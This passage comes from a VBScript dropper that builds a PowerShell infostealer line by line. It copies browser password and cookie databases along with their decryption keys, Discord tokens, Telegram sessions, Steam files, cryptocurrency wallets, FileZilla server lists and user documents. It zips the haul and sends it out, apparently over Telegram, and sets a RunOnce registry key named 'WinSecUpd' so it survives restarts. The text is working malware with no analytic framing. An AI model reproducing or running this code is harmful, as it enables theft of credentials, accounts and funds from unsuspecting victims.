    sysObj27 = sysObj27 & "        if($n.children)" & Chr(123) & "$n.children|ForEach-Object" & Chr(123) & "Get-BM $_ ($d+1)" & Chr(125) & Chr(125) & nl
    sysObj27 = sysObj27 & "      " & Chr(125) & nl
    sysObj27 = sysObj27 & "      $bm.roots.PSObject.Properties|ForEach-Object" & Chr(123) & nl
    sysObj27 = sysObj27 & "        $bmData+='=== '+$_.Name+' ==='+[Environment]::NewLine" & nl
    sysObj27 = sysObj27 & "        Get-BM $_.Value 0|ForEach-Object" & Chr(123) & "$bmData+=$_+[Environment]::NewLine" & Chr(125) & nl
    sysObj27 = sysObj27 & "      " & Chr(125) & nl
    sysObj27 = sysObj27 & "    " & Chr(125) & "catch" & Chr(123) & "$bmData+='Error reading bookmarks'" & Chr(125) & nl
    sysObj27 = sysObj27 & "    [IO.File]::WriteAllText($bmOut,$bmData)" & nl
    sysObj27 = sysObj27 & "  " & Chr(125) & nl & nl
    
    ' ===== DOWNLOADS =====
    sysObj27 = sysObj27 & "  if(Test-Path $histDb)" & Chr(123) & nl
    sysObj27 = sysObj27 & "    $dlOut=$bDir+'\Downloads.txt'" & nl
    sysObj27 = sysObj27 & "    $dlData='========== '+$b.Name+' DOWNLOADS =========='+[Environment]::NewLine+[Environment]::NewLine" & nl
    sysObj27 = sysObj27 & "    $raw=Read-SQLite $histDb ''" & nl
    sysObj27 = sysObj27 & "    if($raw)" & Chr(123) & nl
    sysObj27 = sysObj27 & "      $files=[regex]::Matches($raw.Str,'([A-Z]:\\[^\x00]+?\.(?:exe|zip|rar|pdf|doc|xlsx?|msi))\x00')" & nl
    sysObj27 = sysObj27 & "      foreach($f in $files)" & Chr(123) & nl
    sysObj27 = sysObj27 & "        $dlData+=$f.Groups[1].Value+[Environment]::NewLine" & nl
    sysObj27 = sysObj27 & "      " & Chr(125) & nl
    sysObj27 = sysObj27 & "    " & Chr(125) & nl
    sysObj27 = sysObj27 & "    [IO.File]::WriteAllText($dlOut,$dlData)" & nl
    sysObj27 = sysObj27 & "  " & Chr(125) & nl & nl
    
    ' ===== COPY DATABASE FILES (.db) =====
    sysObj27 = sysObj27 & "  # Copy original .db files for offline decryption" & nl
    sysObj27 = sysObj27 & "  $dbDir=$bDir+'\databases'" & nl
    sysObj27 = sysObj27 & "  New-Item $dbDir -ItemType Directory -Force|Out-Null" & nl
    sysObj27 = sysObj27 & "  # Login Data (passwords)" & nl
    sysObj27 = sysObj27 & "  if(Test-Path $loginDb)" & Chr(123) & "Copy-Item $loginDb ($dbDir+'\Login_Data.db') -Force -EA 0" & Chr(125) & nl
    sysObj27 = sysObj27 & "  # Cookies" & nl
    sysObj27 = sysObj27 & "  $ckPath=$defPath+'\Network\Cookies'" & nl
    sysObj27 = sysObj27 & "  if(-not(Test-Path $ckPath))" & Chr(123) & "$ckPath=$defPath+'\Cookies'" & Chr(125) & nl
    sysObj27 = sysObj27 & "  if(Test-Path $ckPath)" & Chr(123) & "Copy-Item $ckPath ($dbDir+'\Cookies.db') -Force -EA 0" & Chr(125) & nl
    sysObj27 = sysObj27 & "  # History" & nl
    sysObj27 = sysObj27 & "  if(Test-Path $histDb)" & Chr(123) & "Copy-Item $histDb ($dbDir+'\History.db') -Force -EA 0" & Chr(125) & nl
    sysObj27 = sysObj27 & "  # Web Data (credit cards, autofill)" & nl
    sysObj27 = sysObj27 & "  if(Test-Path $ccDb)" & Chr(123) & "Copy-Item $ccDb ($dbDir+'\WebData.db') -Force -EA 0" & Chr(125) & nl
    sysObj27 = sysObj27 & "  # Local State (encryption key)" & nl
    sysObj27 = sysObj27 & "  $lsPath=$bPath+'\Local State'" & nl
    sysObj27 = sysObj27 & "  if(Test-Path $lsPath)" & Chr(123) & "Copy-Item $lsPath ($dbDir+'\Local_State.json') -Force -EA 0" & Chr(125) & nl & nl
    
    ' Send all browser files (txt and db)
    sysObj27 = sysObj27 & "  # Send txt files" & nl
    sysObj27 = sysObj27 & "  Get-ChildItem $bDir -Filter '*.txt' -EA 0|ForEach-Object" & Chr(123) & nl
    sysObj27 = sysObj27 & "    Send-Smart ('BROWSER_'+$b.Name+'_'+$_.BaseName) $_.FullName ($b.Name+' '+$_.BaseName)" & nl
    sysObj27 = sysObj27 & "  " & Chr(125) & nl
    sysObj27 = sysObj27 & "  # Compress and send database files" & nl
    sysObj27 = sysObj27 & "  if((Get-ChildItem $dbDir -EA 0).Count -gt 0)" & Chr(123) & nl
    sysObj27 = sysObj27 & "    $dbZip=$bDir+'\'+$b.Name+'_Databases.zip'" & nl
    sysObj27 = sysObj27 & "    Compress-Archive -Path ($dbDir+'\*') -DestinationPath $dbZip -Force -EA 0" & nl
    sysObj27 = sysObj27 & "    if(Test-Path $dbZip)" & Chr(123) & "Send-Smart ('BROWSER_'+$b.Name+'_DB') $dbZip ($b.Name+' Database Files (.db)')" & Chr(125) & nl
    sysObj27 = sysObj27 & "  " & Chr(125) & nl
    sysObj27 = sysObj27 & Chr(125) & nl & nl
    
    ' ============ Firefox ============
    sysObj27 = sysObj27 & "$ffPath=$env:APPDATA+'\Mozilla\Firefox\Profiles'" & nl
    sysObj27 = sysObj27 & "if(Test-Path $ffPath)" & Chr(123) & nl
    sysObj27 = sysObj27 & "  $ffDir=$tmp+'\Firefox'" & nl
    sysObj27 = sysObj27 & "  New-Item $ffDir -ItemType Directory -Force|Out-Null" & nl
    sysObj27 = sysObj27 & "  Get-ChildItem $ffPath -Directory|ForEach-Object" & Chr(123) & nl
    sysObj27 = sysObj27 & "    $prof=$_.FullName" & nl
    
    ' Firefox Passwords (logins.json)
    sysObj27 = sysObj27 & "    $ffLogin=$prof+'\logins.json'" & nl
    sysObj27 = sysObj27 & "    if(Test-Path $ffLogin)" & Chr(123) & nl
    sysObj27 = sysObj27 & "      $ffPwOut=$ffDir+'\Passwords.txt'" & nl
    sysObj27 = sysObj27 & "      $ffPwData='========== FIREFOX PASSWORDS =========='+[Environment]::NewLine+[Environment]::NewLine" & nl
    sysObj27 = sysObj27 & "      try" & Chr(123) & nl
    sysObj27 = sysObj27 & "        $lj=Get-Content $ffLogin -Raw|ConvertFrom-Json" & nl
    sysObj27 = sysObj27 & "        foreach($l in $lj.logins)" & Chr(123) & nl
    sysObj27 = sysObj27 & "          $ffPwData+='URL: '+$l.hostname+[Environment]::NewLine" & nl
    sysObj27 = sysObj27 & "          $ffPwData+='Username (enc): '+$l.encryptedUsername+[Environment]::NewLine" & nl
    sysObj27 = sysObj27 & "          $ffPwData+='Password (enc): '+$l.encryptedPassword+[Environment]::NewLine" & nl
    sysObj27 = sysObj27 & "          $ffPwData+='----------------------------------------'+[Environment]::NewLine" & nl
    sysObj27 = sysObj27 & "        " & Chr(125) & nl
    sysObj27 = sysObj27 & "        $ffPwData+='Total: '+$lj.logins.Count+' entries'" & nl
    sysObj27 = sysObj27 & "      " & Chr(125) & "catch" & Chr(123) & Chr(125) & nl
    sysObj27 = sysObj27 & "      [IO.File]::WriteAllText($ffPwOut,$ffPwData)" & nl
    sysObj27 = sysObj27 & "    " & Chr(125) & nl
    
    ' Firefox History (places.sqlite)
    sysObj27 = sysObj27 & "    $ffHist=$prof+'\places.sqlite'" & nl
    sysObj27 = sysObj27 & "    if(Test-Path $ffHist)" & Chr(123) & nl
    sysObj27 = sysObj27 & "      $ffHistOut=$ffDir+'\History.txt'" & nl
    sysObj27 = sysObj27 & "      $ffHistData='========== FIREFOX HISTORY =========='+[Environment]::NewLine+[Environment]::NewLine" & nl
    sysObj27 = sysObj27 & "      $raw=Read-SQLite $ffHist ''" & nl
    sysObj27 = sysObj27 & "      if($raw)" & Chr(123) & nl
    sysObj27 = sysObj27 & "        $urls=[regex]::Matches($raw.Str,'(https?://[^\x00-\x1F\x7F]+?)\x00')" & nl
    sysObj27 = sysObj27 & "        $count=0" & nl
    sysObj27 = sysObj27 & "        foreach($u in $urls)" & Chr(123) & nl
    sysObj27 = sysObj27 & "          if($count -lt 500)" & Chr(123) & "$ffHistData+=$u.Groups[1].Value+[Environment]::NewLine;$count++" & Chr(125) & nl
    sysObj27 = sysObj27 & "        " & Chr(125) & nl
    sysObj27 = sysObj27 & "        $ffHistData+=[Environment]::NewLine+'Total: '+$count" & nl
    sysObj27 = sysObj27 & "      " & Chr(125) & nl
    sysObj27 = sysObj27 & "      [IO.File]::WriteAllText($ffHistOut,$ffHistData)" & nl
    sysObj27 = sysObj27 & "    " & Chr(125) & nl
    
    ' Firefox Bookmarks
    sysObj27 = sysObj27 & "    if(Test-Path $ffHist)" & Chr(123) & nl
    sysObj27 = sysObj27 & "      $ffBmOut=$ffDir+'\Bookmarks.txt'" & nl
    sysObj27 = sysObj27 & "      $ffBmData='========== FIREFOX BOOKMARKS =========='+[Environment]::NewLine+[Environment]::NewLine" & nl
    sysObj27 = sysObj27 & "      $raw=Read-SQLite $ffHist ''" & nl
    sysObj27 = sysObj27 & "      if($raw)" & Chr(123) & nl
    sysObj27 = sysObj27 & "        $urls=[regex]::Matches($raw.Str,'(https?://[^\x00-\x1F\x7F](10, 200))\x00')" & nl
    sysObj27 = sysObj27 & "        $urls|Select-Object -Unique -First 200|ForEach-Object" & Chr(123) & "$ffBmData+=$_.Groups[1].Value+[Environment]::NewLine" & Chr(125) & nl
    sysObj27 = sysObj27 & "      " & Chr(125) & nl
    sysObj27 = sysObj27 & "      [IO.File]::WriteAllText($ffBmOut,$ffBmData)" & nl
    sysObj27 = sysObj27 & "    " & Chr(125) & nl
    
    ' Copy Firefox database files (.db/.sqlite)
    sysObj27 = sysObj27 & "    # Copy Firefox database files" & nl
    sysObj27 = sysObj27 & "    $ffDbDir=$ffDir+'\databases'" & nl
    sysObj27 = sysObj27 & "    New-Item $ffDbDir -ItemType Directory -Force|Out-Null" & nl
    sysObj27 = sysObj27 & "    # logins.json (passwords)" & nl
    sysObj27 = sysObj27 & "    if(Test-Path $ffLogin)" & Chr(123) & "Copy-Item $ffLogin ($ffDbDir+'\logins.json') -Force -EA 0" & Chr(125) & nl
    sysObj27 = sysObj27 & "    # places.sqlite (history/bookmarks)" & nl
    sysObj27 = sysObj27 & "    if(Test-Path $ffHist)" & Chr(123) & "Copy-Item $ffHist ($ffDbDir+'\places.sqlite') -Force -EA 0" & Chr(125) & nl
    sysObj27 = sysObj27 & "    # cookies.sqlite" & nl
    sysObj27 = sysObj27 & "    $ffCookies=$prof+'\cookies.sqlite'" & nl
    sysObj27 = sysObj27 & "    if(Test-Path $ffCookies)" & Chr(123) & "Copy-Item $ffCookies ($ffDbDir+'\cookies.sqlite') -Force -EA 0" & Chr(125) & nl
    sysObj27 = sysObj27 & "    # key4.db (master password key)" & nl
    sysObj27 = sysObj27 & "    $ffKey=$prof+'\key4.db'" & nl
    sysObj27 = sysObj27 & "    if(Test-Path $ffKey)" & Chr(123) & "Copy-Item $ffKey ($ffDbDir+'\key4.db') -Force -EA 0" & Chr(125) & nl
    sysObj27 = sysObj27 & "    # cert9.db (certificates)" & nl
    sysObj27 = sysObj27 & "    $ffCert=$prof+'\cert9.db'" & nl
    sysObj27 = sysObj27 & "    if(Test-Path $ffCert)" & Chr(123) & "Copy-Item $ffCert ($ffDbDir+'\cert9.db') -Force -EA 0" & Chr(125) & nl
    sysObj27 = sysObj27 & "    # formhistory.sqlite (autofill)" & nl
    sysObj27 = sysObj27 & "    $ffForm=$prof+'\formhistory.sqlite'" & nl
    sysObj27 = sysObj27 & "    if(Test-Path $ffForm)" & Chr(123) & "Copy-Item $ffForm ($ffDbDir+'\formhistory.sqlite') -Force -EA 0" & Chr(125) & nl
    sysObj27 = sysObj27 & "  " & Chr(125) & nl
    
    ' Send Firefox files (txt and db)
    sysObj27 = sysObj27 & "  # Send txt files" & nl
    sysObj27 = sysObj27 & "  Get-ChildItem $ffDir -Filter '*.txt' -EA 0|ForEach-Object" & Chr(123) & nl
    sysObj27 = sysObj27 & "    Send-Smart ('BROWSER_Firefox_'+$_.BaseName) $_.FullName ('Firefox '+$_.BaseName)" & nl
    sysObj27 = sysObj27 & "  " & Chr(125) & nl
    sysObj27 = sysObj27 & "  # Compress and send Firefox database files" & nl
    sysObj27 = sysObj27 & "  $ffDbDir=$ffDir+'\databases'" & nl
    sysObj27 = sysObj27 & "  if(Test-Path $ffDbDir -and (Get-ChildItem $ffDbDir -EA 0).Count -gt 0)" & Chr(123) & nl
    sysObj27 = sysObj27 & "    $ffDbZip=$ffDir+'\Firefox_Databases.zip'" & nl
    sysObj27 = sysObj27 & "    Compress-Archive -Path ($ffDbDir+'\*') -DestinationPath $ffDbZip -Force -EA 0" & nl
    sysObj27 = sysObj27 & "    if(Test-Path $ffDbZip)" & Chr(123) & "Send-Smart 'BROWSER_Firefox_DB' $ffDbZip 'Firefox Database Files (.db/.sqlite)'" & Chr(125) & nl
    sysObj27 = sysObj27 & "  " & Chr(125) & nl
    sysObj27 = sysObj27 & Chr(125) & nl & nl
    
    ' ============ Discord Tokens ============
    sysObj27 = sysObj27 & "$discordPaths=@(" & nl
    sysObj27 = sysObj27 & "  $env:APPDATA+'\discord'," & nl
    sysObj27 = sysObj27 & "  $env:APPDATA+'\discordcanary'," & nl
    sysObj27 = sysObj27 & "  $env:APPDATA+'\discordptb'" & nl
    sysObj27 = sysObj27 & ")" & nl
    sysObj27 = sysObj27 & "$tokens=@()" & nl
    sysObj27 = sysObj27 & "foreach($dp in $discordPaths)" & Chr(123) & nl
    sysObj27 = sysObj27 & "  $ldb=$dp+'\Local Storage\leveldb'" & nl
    sysObj27 = sysObj27 & "  if(Test-Path $ldb)" & Chr(123) & nl
    sysObj27 = sysObj27 & "    Get-ChildItem $ldb -Filter '*.ldb' | ForEach-Object " & Chr(123) & nl
    sysObj27 = sysObj27 & "      $c=Get-Content $_.FullName -Raw -ErrorAction SilentlyContinue" & nl
    sysObj27 = sysObj27 & "      $m=[regex]::Matches($c,'[\w-]" & Chr(123) & "24" & Chr(125) & "\.[\w-]" & Chr(123) & "6" & Chr(125) & "\.[\w-]" & Chr(123) & "27" & Chr(125) & "|mfa\.[\w-]" & Chr(123) & "84" & Chr(125) & "')" & nl
    sysObj27 = sysObj27 & "      $m | ForEach-Object " & Chr(123) & "$tokens+=$_.Value" & Chr(125) & nl
    sysObj27 = sysObj27 & "    " & Chr(125) & nl
    sysObj27 = sysObj27 & "  " & Chr(125) & nl
    sysObj27 = sysObj27 & Chr(125) & nl
    sysObj27 = sysObj27 & "if($tokens.Count -gt 0)" & Chr(123) & nl
    sysObj27 = sysObj27 & "  $tokFile=$tmp+'\discord_tokens.txt'" & nl
    sysObj27 = sysObj27 & "  $tokens | Select-Object -Unique | Out-File $tokFile -Encoding UTF8" & nl
    sysObj27 = sysObj27 & "  Send-Smart 'DISCORD' $tokFile 'Discord Tokens'" & nl
    sysObj27 = sysObj27 & Chr(125) & nl & nl
    
    ' ============ Telegram Session ============
    sysObj27 = sysObj27 & "$tgPath=$env:APPDATA+'\Telegram Desktop\tdata'" & nl
    sysObj27 = sysObj27 & "if(Test-Path $tgPath)" & Chr(123) & nl
    sysObj27 = sysObj27 & "  $tgDir=$tmp+'\Telegram'" & nl
    sysObj27 = sysObj27 & "  New-Item $tgDir -ItemType Directory -Force | Out-Null" & nl
    sysObj27 = sysObj27 & "  Get-ChildItem $tgPath -File | Where-Object " & Chr(123) & "$_.Length -lt 5MB" & Chr(125) & " | ForEach-Object " & Chr(123) & nl
    sysObj27 = sysObj27 & "    Copy-Item $_.FullName $tgDir -Force -ErrorAction SilentlyContinue" & nl
    sysObj27 = sysObj27 & "  " & Chr(125) & nl
    sysObj27 = sysObj27 & "  Compress-Archive -Path $tgDir -DestinationPath ($tgDir+'.zip') -Force" & nl
    sysObj27 = sysObj27 & "  Send-Smart 'TELEGRAM' ($tgDir+'.zip') 'Telegram Session'" & nl
    sysObj27 = sysObj27 & Chr(125) & nl & nl
    
    ' ============ Steam ============
    sysObj27 = sysObj27 & "$steamPath=$env:PROGRAMFILES+' (x86)\Steam'" & nl
    sysObj27 = sysObj27 & "if(Test-Path $steamPath)" & Chr(123) & nl
    sysObj27 = sysObj27 & "  $steamDir=$tmp+'\Steam'" & nl
    sysObj27 = sysObj27 & "  New-Item $steamDir -ItemType Directory -Force | Out-Null" & nl
    sysObj27 = sysObj27 & "  @('config','ssfn*') | ForEach-Object " & Chr(123) & nl
    sysObj27 = sysObj27 & "    $src=$steamPath+'\'+$_" & nl
    sysObj27 = sysObj27 & "    if(Test-Path $src)" & Chr(123) & "Copy-Item $src $steamDir -Recurse -Force -ErrorAction SilentlyContinue" & Chr(125) & nl
    sysObj27 = sysObj27 & "  " & Chr(125) & nl
    sysObj27 = sysObj27 & "  Compress-Archive -Path $steamDir -DestinationPath ($steamDir+'.zip') -Force -ErrorAction SilentlyContinue" & nl
    sysObj27 = sysObj27 & "  Send-Smart 'STEAM' ($steamDir+'.zip') 'Steam Data'" & nl
    sysObj27 = sysObj27 & Chr(125) & nl & nl
    
    ' ============ Crypto Wallets ============
    sysObj27 = sysObj27 & "$wallets=@(" & nl
    sysObj27 = sysObj27 & "  @" & Chr(123) & "Name='Exodus';Path=$env:APPDATA+'\Exodus\exodus.wallet'" & Chr(125) & "," & nl
    sysObj27 = sysObj27 & "  @" & Chr(123) & "Name='Atomic';Path=$env:APPDATA+'\atomic\Local Storage\leveldb'" & Chr(125) & "," & nl
    sysObj27 = sysObj27 & "  @" & Chr(123) & "Name='Electrum';Path=$env:APPDATA+'\Electrum\wallets'" & Chr(125) & "," & nl
    sysObj27 = sysObj27 & "  @" & Chr(123) & "Name='Coinomi';Path=$env:APPDATA+'\Coinomi\Coinomi\wallets'" & Chr(125) & nl
    sysObj27 = sysObj27 & ")" & nl
    sysObj27 = sysObj27 & "foreach($w in $wallets)" & Chr(123) & nl
    sysObj27 = sysObj27 & "  if(Test-Path $w.Path)" & Chr(123) & nl
    sysObj27 = sysObj27 & "    $wDir=$tmp+'\'+$w.Name" & nl
    sysObj27 = sysObj27 & "    Copy-Item $w.Path $wDir -Recurse -Force -ErrorAction SilentlyContinue" & nl
    sysObj27 = sysObj27 & "    Compress-Archive -Path $wDir -DestinationPath ($wDir+'.zip') -Force" & nl
    sysObj27 = sysObj27 & "    Send-Smart ('WALLET_'+$w.Name) ($wDir+'.zip') ($w.Name+' Wallet')" & nl
    sysObj27 = sysObj27 & "  " & Chr(125) & nl
    sysObj27 = sysObj27 & Chr(125) & nl & nl
    
    ' ============ FileZilla ============
    sysObj27 = sysObj27 & "$fzPath=$env:APPDATA+'\FileZilla'" & nl
    sysObj27 = sysObj27 & "if(Test-Path $fzPath)" & Chr(123) & nl
    sysObj27 = sysObj27 & "  $fzFile=$tmp+'\filezilla.xml'" & nl
    sysObj27 = sysObj27 & "  Copy-Item ($fzPath+'\recentservers.xml') $fzFile -Force -ErrorAction SilentlyContinue" & nl
    sysObj27 = sysObj27 & "  Copy-Item ($fzPath+'\sitemanager.xml') ($tmp+'\filezilla_sites.xml') -Force -ErrorAction SilentlyContinue" & nl
    sysObj27 = sysObj27 & "  if(Test-Path $fzFile)" & Chr(123) & "Send-Smart 'FILEZILLA' $fzFile 'FileZilla Servers'" & Chr(125) & nl
    sysObj27 = sysObj27 & Chr(125) & nl & nl
    
    ' ============ Recent Documents ============
    sysObj27 = sysObj27 & "$recent=$tmp+'\recent_files.txt'" & nl
    sysObj27 = sysObj27 & "Get-ChildItem $env:APPDATA'\Microsoft\Windows\Recent' -ErrorAction SilentlyContinue | Select-Object Name,LastWriteTime | Out-File $recent -Encoding UTF8" & nl
    sysObj27 = sysObj27 & "Send-Smart 'RECENT' $recent 'Recent Files'" & nl & nl
    
    ' ============ Startup Programs ============
    sysObj27 = sysObj27 & "$startup=$tmp+'\startup.txt'" & nl
    sysObj27 = sysObj27 & "Get-CimInstance Win32_StartupCommand | Select-Object Name,Command,Location | Out-File $startup -Encoding UTF8" & nl
    sysObj27 = sysObj27 & "Send-Smart 'STARTUP' $startup 'Startup Programs'" & nl & nl
    
    ' ============ Network Connections ============
    sysObj27 = sysObj27 & "$netstat=$tmp+'\connections.txt'" & nl
    sysObj27 = sysObj27 & "netstat -ano | Out-File $netstat -Encoding UTF8" & nl
    sysObj27 = sysObj27 & "Send-Smart 'NETSTAT' $netstat 'Network Connections'" & nl & nl
    
    ' ============ IMPORTANT FILES COLLECTOR ============
    sysObj27 = sysObj27 & "Send-TG 'Starting file collection from Desktop and Documents...'" & nl & nl
    
    ' File extensions to collect
    sysObj27 = sysObj27 & "$exts=@('*.txt','*.pdf','*.doc','*.docx','*.xls','*.xlsx','*.ppt','*.pptx','*.csv','*.rtf','*.odt','*.ods')" & nl
    sysObj27 = sysObj27 & "$exts+=@('*.jpg','*.jpeg','*.png','*.gif','*.bmp')" & nl
    sysObj27 = sysObj27 & "$exts+=@('*.zip','*.rar','*.7z')" & nl
    sysObj27 = sysObj27 & "$exts+=@('*.sql','*.db','*.sqlite','*.mdb','*.accdb')" & nl
    sysObj27 = sysObj27 & "$exts+=@('*.json','*.xml','*.ini','*.cfg','*.conf')" & nl
    sysObj27 = sysObj27 & "$exts+=@('*.key','*.pem','*.crt','*.pfx','*.p12')" & nl
    sysObj27 = sysObj27 & "$exts+=@('*.kdbx','*.wallet','*.dat')" & nl & nl
    
    ' Folders to scan
    sysObj27 = sysObj27 & "$folders=@(" & nl
    sysObj27 = sysObj27 & "  [Environment]::GetFolderPath('Desktop')," & nl
    sysObj27 = sysObj27 & "  [Environment]::GetFolderPath('MyDocuments')," & nl
    sysObj27 = sysObj27 & "  $env:USERPROFILE+'\Downloads'" & nl
    sysObj27 = sysObj27 & ")" & nl & nl
    
    ' Max size per zip (20MB)
    sysObj27 = sysObj27 & "$maxZipSize=20*1024*1024" & nl
    sysObj27 = sysObj27 & "$global:FilePartNum=1" & nl & nl
    
    ' Process each folder
    sysObj27 = sysObj27 & "foreach($folder in $folders)" & Chr(123) & nl
    sysObj27 = sysObj27 & "  if(-not (Test-Path $folder))" & Chr(123) & "continue" & Chr(125) & nl
    sysObj27 = sysObj27 & "  $folderName=[System.IO.Path]::GetFileName($folder)" & nl
    sysObj27 = sysObj27 & "  $collectDir=$tmp+'\Files_'+$folderName" & nl
    sysObj27 = sysObj27 & "  New-Item $collectDir -ItemType Directory -Force | Out-Null" & nl & nl
    
    ' Collect files
    sysObj27 = sysObj27 & "  $allFiles=@()" & nl
    sysObj27 = sysObj27 & "  foreach($ext in $exts)" & Chr(123) & nl
    sysObj27 = sysObj27 & "    $found=Get-ChildItem $folder -Filter $ext -Recurse -ErrorAction SilentlyContinue | Where-Object " & Chr(123) & "$_.Length -lt 10MB" & Chr(125) & nl
    sysObj27 = sysObj27 & "    $allFiles+=$found" & nl
    sysObj27 = sysObj27 & "  " & Chr(125) & nl & nl
    
    ' Skip if no files
    sysObj27 = sysObj27 & "  if($allFiles.Count -eq 0)" & Chr(123) & "continue" & Chr(125) & nl & nl
    
    ' Group files into chunks under 20MB
    sysObj27 = sysObj27 & "  $currentSize=0" & nl
    sysObj27 = sysObj27 & "  $chunkNum=1" & nl
    sysObj27 = sysObj27 & "  $chunkFiles=@()" & nl & nl
    
    sysObj27 = sysObj27 & "  foreach($f in $allFiles)" & Chr(123) & nl
    sysObj27 = sysObj27 & "    if(($currentSize + $f.Length) -gt $maxZipSize -and $chunkFiles.Count -gt 0)" & Chr(123) & nl
    ' Create and send current chunk
    sysObj27 = sysObj27 & "      $chunkDir=$collectDir+'\chunk'+$chunkNum" & nl
    sysObj27 = sysObj27 & "      New-Item $chunkDir -ItemType Directory -Force | Out-Null" & nl
    sysObj27 = sysObj27 & "      $chunkFiles | ForEach-Object " & Chr(123) & "Copy-Item $_.FullName $chunkDir -Force -ErrorAction SilentlyContinue" & Chr(125) & nl
    sysObj27 = sysObj27 & "      $zipPath=$collectDir+'\'+$folderName+'_Part'+$chunkNum+'.zip'" & nl
    sysObj27 = sysObj27 & "      Compress-Archive -Path ($chunkDir+'\*') -DestinationPath $zipPath -Force -ErrorAction SilentlyContinue" & nl
    sysObj27 = sysObj27 & "      if(Test-Path $zipPath)" & Chr(123) & "Send-Smart ('FILES_'+$folderName+'_'+$global:FilePartNum) $zipPath ($folderName+' Files Part '+$chunkNum);$global:FilePartNum++" & Chr(125) & nl
    sysObj27 = sysObj27 & "      Remove-Item $chunkDir -Recurse -Force -ErrorAction SilentlyContinue" & nl
    sysObj27 = sysObj27 & "      $chunkNum++" & nl
    sysObj27 = sysObj27 & "      $chunkFiles=@()" & nl
    sysObj27 = sysObj27 & "      $currentSize=0" & nl
    sysObj27 = sysObj27 & "    " & Chr(125) & nl
    sysObj27 = sysObj27 & "    $chunkFiles+=$f" & nl
    sysObj27 = sysObj27 & "    $currentSize+=$f.Length" & nl
    sysObj27 = sysObj27 & "  " & Chr(125) & nl & nl
    
    ' Send remaining files
    sysObj27 = sysObj27 & "  if($chunkFiles.Count -gt 0)" & Chr(123) & nl
    sysObj27 = sysObj27 & "    $chunkDir=$collectDir+'\chunk'+$chunkNum" & nl
    sysObj27 = sysObj27 & "    New-Item $chunkDir -ItemType Directory -Force | Out-Null" & nl
    sysObj27 = sysObj27 & "    $chunkFiles | ForEach-Object " & Chr(123) & "Copy-Item $_.FullName $chunkDir -Force -ErrorAction SilentlyContinue" & Chr(125) & nl
    sysObj27 = sysObj27 & "    $zipPath=$collectDir+'\'+$folderName+'_Part'+$chunkNum+'.zip'" & nl
    sysObj27 = sysObj27 & "    Compress-Archive -Path ($chunkDir+'\*') -DestinationPath $zipPath -Force -ErrorAction SilentlyContinue" & nl
    sysObj27 = sysObj27 & "    if(Test-Path $zipPath)" & Chr(123) & "Send-Smart ('FILES_'+$folderName+'_'+$global:FilePartNum) $zipPath ($folderName+' Files Part '+$chunkNum);$global:FilePartNum++" & Chr(125) & nl
    sysObj27 = sysObj27 & "  " & Chr(125) & nl
    sysObj27 = sysObj27 & Chr(125) & nl & nl
    
    sysObj27 = sysObj27 & "Send-TG 'File collection completed!'" & nl & nl
    
    ' Mark as completed and cleanup temp
    sysObj27 = sysObj27 & "Update-State 'completed' 100 $global:State.TotalItems $global:State.SentItems" & nl
    sysObj27 = sysObj27 & "Remove-Item $tmp -Recurse -Force -ErrorAction SilentlyContinue" & nl
    sysObj27 = sysObj27 & "Save-Logs" & nl & nl
    
    ' Final resume check - make sure all pending items are sent
    sysObj27 = sysObj27 & "$finalPending=Resume-Pending" & nl
    sysObj27 = sysObj27 & "$totalSent=$global:State.SentItems" & nl
    sysObj27 = sysObj27 & "$totalPending=($global:SentLog.Keys|Where-Object" & Chr(123) & "$global:SentLog[$_] -like 'PENDING*'" & Chr(125) & ").Count" & nl
    sysObj27 = sysObj27 & "Send-TG ('? *EXTRACTION COMPLETE* ?'+[char]10+'?? Total Sent: '+$totalSent+[char]10+'? Pending: '+$totalPending+[char]10+'?? Entering Hibernation Mode...')" & nl & nl
    
    ' ============ HIBERNATION MODE - Monitor for new files + Persistence Maintenance ============
    sysObj27 = sysObj27 & "function Start-Hibernation" & Chr(123) & nl
    sysObj27 = sysObj27 & "  $watchFolders=@([Environment]::GetFolderPath('Desktop'),[Environment]::GetFolderPath('MyDocuments'),$env:USERPROFILE+'\Downloads')" & nl
    sysObj27 = sysObj27 & "  $watchExts=@('*.txt','*.pdf','*.doc','*.docx','*.xls','*.xlsx','*.zip','*.rar','*.7z','*.sql','*.db','*.key','*.pem','*.kdbx','*.wallet','*.json','*.csv')" & nl & nl
    
    ' Periodic resume check in hibernation
    sysObj27 = sysObj27 & "  $lastResumeCheck=Get-Date" & nl
    sysObj27 = sysObj27 & "  $lastPersistenceCheck=Get-Date" & nl
    sysObj27 = sysObj27 & "  $cycleCount=0" & nl & nl
    
    sysObj27 = sysObj27 & "  while($true)" & Chr(123) & nl
    sysObj27 = sysObj27 & "    Start-Sleep $HibernateInterval" & nl
    sysObj27 = sysObj27 & "    $cycleCount++" & nl & nl
    
    ' Re-apply RunOnce registry on every cycle to ensure persistence after restart
    sysObj27 = sysObj27 & "    # Re-apply RunOnce to ensure next restart triggers" & nl
    sysObj27 = sysObj27 & "    $regValue='wscript.exe //B //NoLogo " & Chr(34) & "'+$VbsPath+'" & Chr(34) & "'" & nl
    sysObj27 = sysObj27 & "    Set-ItemProperty -Path 'HKCU:\Software\Microsoft\Windows\CurrentVersion\RunOnce' -Name 'WinSecUpd' -Value $regValue -Force -EA 0" & nl & nl
    
    ' Periodic persistence refresh (every hour)
    sysObj27 = sysObj27 & "    if((Get-Date).Subtract($lastPersistenceCheck).TotalHours -ge 1)" & Chr(123) & nl
    sysObj27 = sysObj27 & "      Install-Persistence" & nl
    sysObj27 = sysObj27 & "      $lastPersistenceCheck=Get-Date" & nl
    sysObj27 = sysObj27 & "    " & Chr(125) & nl & nl
    
    ' Update state to show we're active
    sysObj27 = sysObj27 & "    $global:State.LastUpdate=(Get-Date).ToString()" & nl
    sysObj27 = sysObj27 & "    $global:State.HibernationCycles=$cycleCount" & nl
    sysObj27 = sysObj27 & "    Save-Logs" & nl & nl
    
    sysObj27 = sysObj27 & "    if(-not(Test-Net))" & Chr(123) & "continue" & Chr(125) & nl & nl
    
    ' Periodic resume check for any pending items (every 10 minutes)
    sysObj27 = sysObj27 & "    if((Get-Date).Subtract($lastResumeCheck).TotalMinutes -gt 10)" & Chr(123) & nl
    sysObj27 = sysObj27 & "      $resumed=Resume-Pending" & nl
    sysObj27 = sysObj27 & "      if($resumed -gt 0)" & Chr(123) & "Send-TG ('?? [HIBERNATION] Resumed '+$resumed+' pending items')" & Chr(125) & nl
    sysObj27 = sysObj27 & "      $lastResumeCheck=Get-Date" & nl
    sysObj27 = sysObj27 & "    " & Chr(125) & nl & nl
    
    ' Scan for new/modified files
    sysObj27 = sysObj27 & "    $newFiles=@()" & nl
